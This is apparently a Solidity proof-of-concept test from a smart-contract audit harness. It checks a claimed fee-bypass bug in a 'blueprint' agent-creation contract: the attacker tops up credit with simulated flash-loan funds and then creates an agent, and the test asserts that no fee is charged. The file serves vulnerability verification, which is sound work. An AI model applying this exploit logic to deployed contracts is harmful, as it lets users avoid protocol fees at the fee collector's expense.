// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L10b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));
        _victim(blueprint.feeCollectionWalletAddress());

        // Admin configures the payment token and the agent-creation / update fees.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        // Simulated flash-loan proceeds: attacker holds 200e18 of the payment token.
        mockToken.mint(attacker, 200e18);

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        // Step 3 of the claim: top up 100e18, inflating userTopUpMp[attacker][token].
        blueprint.userTopUp(address(mockToken), 100e18);
        vm.stopPrank();

        assertEq(
            blueprint.userTopUpMp(attacker, address(mockToken)),
            100e18,
            "top-up credit not recorded"
        );

        // Step 5 of the claim: create an agent expecting the inflated top-up credit
        // to cover the 100e18 creation fee so no further payWithERC20 transfer occurs.
        uint256 balBefore = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://app.crestal.network", address(mockToken)
        );
        uint256 balAfter = mockToken.balanceOf(attacker);

        // Harmful outcome claimed: the fee is NOT charged because the top-up credit covers it.
        assertEq(balAfter, balBefore, "fee was charged despite inflated userTopUpMp credit");
    }
}

